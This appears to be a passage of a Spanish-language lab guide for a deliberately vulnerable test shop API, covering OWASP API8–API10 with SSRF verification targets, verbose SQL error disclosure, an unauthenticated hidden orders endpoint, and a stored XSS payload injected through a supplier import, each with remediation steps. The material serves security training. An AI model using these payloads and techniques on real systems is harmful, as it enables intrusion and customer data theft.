POST /api/v1/products/1000/image/import con http://127.0.0.1:80/ o http://127.0.0.1:80/staff debe rechazar el destino. La vista previa no debe contener HTML interno ni JSON de empleados.

Las instrucciones se basan en las pruebas HTTP del repositorio y en los datos iniciales del laboratorio. Ejecuta las pruebas únicamente en un entorno aislado; puedes restaurar los datos mediante Restablecer datos del laboratorio.

---

## API08:2023 — Configuración de seguridad incorrecta

Desafío 8 de 10

**Configuración de seguridad incorrecta**

### Objetivo del desafío

La tienda permite a los clientes ver los detalles de sus pedidos.

**¿Es posible provocar un error que revele información interna de la aplicación?**

### Guía técnica

Consulta el procedimiento completo del laboratorio: peticiones HTTP, respuestas de la API, resultados esperados, causa raíz y remediación.

#### Explotación paso a paso

##### Paso 1. Autenticarse como Alice

Inicia sesión con la cuenta de demostración de Alice y copia el access_token actual. Este token es obligatorio: no se puede acceder al endpoint vulnerable sin autenticación.

**Petición**

```text
POST /api/v1/auth/login HTTP/1.1
Content-Type: application/json

{"email":"alice@tech-store.com","password":"AliceDemo!2026"}
```

**Respuesta**

```text
HTTP/1.1 200 OK
Content-Type: application/json

{"access_token":"<ALICE_TOKEN>","token_type":"Bearer","expires_in":3600}
```

**Resultado esperado:** Alice recibe un JWT válido. El fragmento de respuesta omite el objeto user y sustituye el JWT dinámico real por un marcador de posición.

##### Paso 2. Confirmar el comportamiento legítimo de los detalles de pedidos

Con el JWT de Alice, solicita un ID de pedido real antes de modificar la entrada. En los datos iniciales, el pedido 5001 pertenece a Alice.

**Petición**

```text
GET /api/v1/orders/5001 HTTP/1.1
Authorization: Bearer <ALICE_TOKEN>
```

**Respuesta**

```text
HTTP/1.1 200 OK
Content-Type: application/json

{"order":{"id":5001,"customer_id":101,"status":"confirmed","total":"29.00"}}
```

**Resultado esperado:** HTTP 200 y los detalles del pedido de Alice. El fragmento omite la fecha de creación y el array de productos; este es el comportamiento normal de referencia.

##### Paso 3. Provocar diagnósticos de error detallados con un ID sencillo

En Burp Repeater, sustituye únicamente el identificador numérico del pedido por abc y conserva el JWT de Alice sin cambios.

**Petición**

```text
GET /api/v1/orders/abc HTTP/1.1
Authorization: Bearer <ALICE_TOKEN>
```

**Respuesta**

```text
HTTP/1.1 500 Internal Server Error
Content-Type: application/json

{"error":"Database query failed","detail":"<DATABASE_EXCEPTION>","stack":"<RUNTIME_STACK_TRACE>","query":"SELECT id,customer_id,total_cents FROM orders WHERE id = ? AND (","source":"apps/api/src/api8.ts","parameter":"abc"}
```

**Resultado esperado:** HTTP 500 en lugar de un 400 mínimo. La respuesta incluye una excepción de base de datos, texto SQL, traza de pila y ruta interna. Los marcadores detail y stack representan cadenas que dependen del entorno.

##### Paso 4. Confirmar la divulgación de información

Inspecciona cada campo JSON devuelto e identifica nombres de tablas o columnas en query, nombre del archivo fuente interno en source y detalles de ejecución del servidor en stack. Esto demuestra divulgación detallada de errores, no inyección SQL.

**Petición**

```text
GET /api/v1/orders/abc HTTP/1.1
Authorization: Bearer <ALICE_TOKEN>
```

**Resultado esperado:** La misma solicitud malformada expone de forma reproducible diagnósticos internos a un cliente autenticado normal. El cliente no debería recibir consultas SQL, trazas de pila ni rutas de código fuente.

#### Causa raíz

Cuando un solicitante autenticado proporciona un ID de pedido inválido, el controlador intencionalmente vulnerable ejecuta una consulta incorrecta a la base de datos y serializa la excepción, el SQL y la traza de pila en la respuesta HTTP.

#### Remediación

Valida los ID de pedidos al recibir la solicitud de API y devuelve errores HTTP 400 genéricos. Registra internamente los detalles técnicos sin exponer consultas, trazas de pila ni rutas del código fuente a los clientes.

#### Verificación después de la corrección

GET /api/v1/orders/abc con un JWT válido de Alice debe devolver HTTP 400 y un cuerpo mínimo, por ejemplo {"error":"Invalid order ID"}, sin campos query, stack, source ni detail. Los ID válidos deben seguir funcionando.

Las instrucciones se basan en las pruebas HTTP del repositorio y en los datos iniciales del laboratorio. Ejecuta las pruebas únicamente en un entorno aislado; puedes restaurar los datos mediante Restablecer datos del laboratorio.

---

## API09:2023 — Gestión incorrecta del inventario de API

Desafío 9 de 10

**Gestión incorrecta del inventario de API**

### Objetivo del desafío

La tienda ofrece una API documentada para que los clientes consulten sus pedidos.

**¿Es posible descubrir un endpoint oculto que exponga pedidos sin autenticación?**

### Guía técnica

Consulta el procedimiento completo del laboratorio: peticiones HTTP, respuestas de la API, resultados esperados, causa raíz y remediación.

#### Explotación paso a paso

##### Paso 1. Descubrir la API de pedidos alternativa en JavaScript

Abre /shop, presiona F12 y localiza el paquete principal en Sources > /assets/ (index-<hash>.js). Formatea el código o utiliza un embellecedor de JavaScript. Busca el término general orders y examina las referencias a la API encontradas; no busques una ruta que aún no conozcas.

**Petición**

```text
JavaScript source search: orders
```

**Respuesta**

```text
orders: "/api/v1/orders",
ordersV2: "/api/v2/orders-test"
```

**Resultado esperado:** El paquete hace referencia tanto a /api/v1/orders, la ruta admitida, como a /api/v2/orders-test, la ruta no documentada. El fragmento representa la referencia relevante del código; el empaquetado puede renombrar las variables locales.

##### Paso 2. Confirmar que el endpoint documentado requiere autenticación

En Burp Repeater, llama a la API principal de pedidos sin la cabecera Authorization.

**Petición**

```text
GET /api/v1/orders HTTP/1.1
Host: 10.10.10.10:8090
```

**Respuesta**

```text
HTTP/1.1 401 Unauthorized
Content-Type: application/json

{"error":"Unauthorized"}
```

**Resultado esperado:** HTTP 401. La API admitida para el historial de pedidos del cliente requiere un token.

##### Paso 3. Consultar la versión no documentada sin token

Cambia la ruta por el endpoint v2 descubierto en JavaScript. No incluyas Authorization ni cookies de sesión.

**Petición**

```text
GET /api/v2/orders-test HTTP/1.1
Host: 10.10.10.10:8090
```

**Respuesta**

```text
HTTP/1.1 200 OK
Content-Type: application/json

{"orders":[{"id":5002,"customer_id":102,"status":"confirmed","total":"229.00","created_at":"2026-01-01T00:00:00Z","customer":{"id":102,"name":"Bob Wilson","email":"bob@tech-store.com"},"items":[{"product_id":1003,"name":"27-inch Monitor","quantity":1,"unit_price":"229.00","subtotal":"229.00"}],"payment":null},{"id":5001,"customer_id":101,"status":"confirmed","total":"29.00","created_at":"2026-01-01T00:00:00Z","customer":{"id":101,"name":"Alice Morgan","email":"alice@tech-store.com"},"items":[{"product_id":1002,"name":"Wireless Mouse","quantity":1,"unit_price":"29.00","subtotal":"29.00"}],"payment":null}]}
```

**Resultado esperado:** HTTP 200 sin autenticación. En los datos iniciales, la respuesta contiene los pedidos de Alice y Bob; si existen compras adicionales, el mismo array incluye todos los pedidos almacenados, desde el más reciente.

##### Paso 4. Verificar el exceso de información y la falta de inventario

Inspecciona customer, items y payment en registros con diferentes valores de customer_id. Compara la respuesta con la lista protegida de v1. Para nuevos pedidos pagados, payment solo contiene metadatos ficticios enmascarados; los pedidos iniciales tienen payment:null.

**Petición**

```text
GET /api/v2/orders-test HTTP/1.1
Host: 10.10.10.10:8090
```

**Resultado esperado:** El endpoint sin administrar filtra los historiales de todos los clientes, nombres, correos, productos comprados, cantidades, precios y cualquier dato de pago enmascarado disponible, como marca, last4 y status. No figura en el inventario oficial de Swagger.

#### Causa raíz

Un endpoint experimental v2 publicado falta en el inventario de API administrado, no exige autenticación ni autorización por cliente y devuelve todos los pedidos con detalles innecesarios sobre clientes y compras.

#### Remediación

Inventaría todas las versiones y endpoints publicados de la API. Retira las rutas obsoletas o experimentales; si se mantienen, aplica verificación JWT uniforme, autorización limitada al cliente y minimización de datos.

#### Verificación después de la corrección

GET /api/v2/orders-test sin la cabecera Authorization debe devolver HTTP 404 si se retira o HTTP 401 si se protege. Si se mantiene, la ruta debe devolver únicamente los pedidos accesibles para el cliente autenticado y omitir datos personales o de pago innecesarios.

Las instrucciones se basan en las pruebas HTTP del repositorio y en los datos iniciales del laboratorio. Ejecuta las pruebas únicamente en un entorno aislado; puedes restaurar los datos mediante Restablecer datos del laboratorio.

---

## API10:2023 — Consumo inseguro de API

Desafío 10 de 10

**Consumo inseguro de API de terceros**

### Objetivo del desafío

La tienda importa actualizaciones de productos desde su proveedor externo, Meridian Supply.

**¿Es posible ejecutar JavaScript malicioso en la tienda a través del proveedor?**

### Guía técnica

Consulta el procedimiento completo del laboratorio: peticiones HTTP, respuestas de la API, resultados esperados, causa raíz y remediación.

#### Explotación paso a paso

##### Paso 1. Insertar HTML en la descripción del proveedor

Abre http://10.10.10.10:8091/supplier/login e inicia sesión como admin/admin. Busca Wireless Headphones, sustituye únicamente su descripción por el HTML de prueba y guarda los cambios; conserva el precio 79.99. Puedes inspeccionar el PATCH equivalente del portal del proveedor con Burp.

**Petición**

```text
PATCH /supplier/products/SUP-1002 HTTP/1.1
Host: 10.10.10.10:8091
Cookie: meridian_session=<SUPPLIER_SESSION>
Content-Type: application/json

{"price":"79.99","description":"<img src=x onerror=alert(1)>"}
```

**Respuesta**

```text
HTTP/1.1 200 OK
Content-Type: application/json

{"product":{"id":"SUP-1002","name":"Wireless Headphones","price":"79.99","description":"<img src=x onerror=alert(1)>","version":2}}
```

**Resultado esperado:** El proveedor guarda una revisión más reciente del producto; la versión 2 es ilustrativa para un laboratorio recién restablecido. El fragmento de respuesta omite image_url y las marcas de tiempo. La tienda todavía no ha sincronizado el cambio.

##### Paso 2. Identificar la revisión del proveedor pendiente de importar

Inicia sesión en Super Insecure Tech Store como administrador, abre /integrations y selecciona Refresh pending. También puedes capturar su solicitud autenticada a la API.

**Petición**

```text
GET /api/v1/admin/integrations/supplier/pending HTTP/1.1
Host: 10.10.10.10:8090
Authorization: Bearer <ADMIN_TOKEN>
```

**Respuesta**

```text
HTTP/1.1 200 OK
Content-Type: application/json

{"pending":[{"id":"SUP-1002","name":"Wireless Headphones","description":"<img src=x onerror=alert(1)>","price":"79.99","version":2}]}
```

**Resultado esperado:** La lista de pendientes incluye SUP-1002 porque la revisión del proveedor es más nueva que la versión importada por la tienda. El fragmento omite los metadatos opcionales.

##### Paso 3. Importar la descripción controlada por el proveedor

En Integraciones, pulsa Update Pending Products. Observa la solicitud de la API con Burp: la tienda obtiene los datos del proveedor externo y almacena la descripción modificada sin sanearla.

**Petición**

```text
POST /api/v1/admin/integrations/supplier/sync HTTP/1.1
Host: 10.10.10.10:8090
Authorization: Bearer <ADMIN_TOKEN>
```

**Respuesta**

```text
HTTP/1.1 200 OK
Content-Type: application/json

{"updated":1,"details":[{"id":"SUP-1002","price":"79.99","description":"<img src=x onerror=alert(1)>"}]}
```

**Resultado esperado:** La importación informa que se actualizó un producto del proveedor (si solo SUP-1002 está pendiente). El nuevo HTML se guarda como descripción del producto, mientras que el precio unitario permanece en 79.99.

##### Paso 4. Confirmar XSS almacenado en el navegador del cliente

Primero consulta el producto para confirmar que su descripción contiene el HTML. Después abre /shop en una pestaña nueva del navegador y busca Wireless Headphones. Una cadena JSON por sí sola no demuestra ejecución de JavaScript; la alerta del navegador constituye la evidencia.

**Petición**

```text
GET /api/v1/products/1101 HTTP/1.1
Host: 10.10.10.10:8090

Open http://10.10.10.10:8090/shop in the browser
```

**Respuesta**

```text
HTTP/1.1 200 OK
Content-Type: application/json

{"product":{"id":1101,"name":"Wireless Headphones","price":"79.99","description":"<img src=x onerror=alert(1)>"}}
```

**Resultado esperado:** La API del producto devuelve el HTML almacenado sin escapar y la tienda lo renderiza como HTML. El navegador ejecuta alert(1) y muestra 1. La respuesta de producto del ejemplo incluye únicamente los campos relevantes.

#### Causa raíz

La tienda confía en el catálogo de productos de un tercero y almacena la descripción como HTML. Después, el frontend React renderiza valores controlados por el proveedor mediante dangerouslySetInnerHTML sin saneamiento.

#### Remediación

Valida las cargas útiles del proveedor, renderiza las descripciones no confiables como texto escapado (o aplica una lista estricta de etiquetas HTML permitidas) y añade una CSP como defensa adicional. Conserva la validación de precios y otros controles de integridad del proveedor.

#### Verificación después de la corrección

Después de guardar y sincronizar la misma descripción, GET /api/v1/products/1101 puede devolver texto seguro o marcado saneado, pero abrir /shop nunca debe ejecutar JavaScript procedente de esa descripción.

Las instrucciones se basan en las pruebas HTTP del repositorio y en los datos iniciales del laboratorio. Ejecuta las pruebas únicamente en un entorno aislado; puedes restaurar los datos mediante Restablecer datos del laboratorio.

---
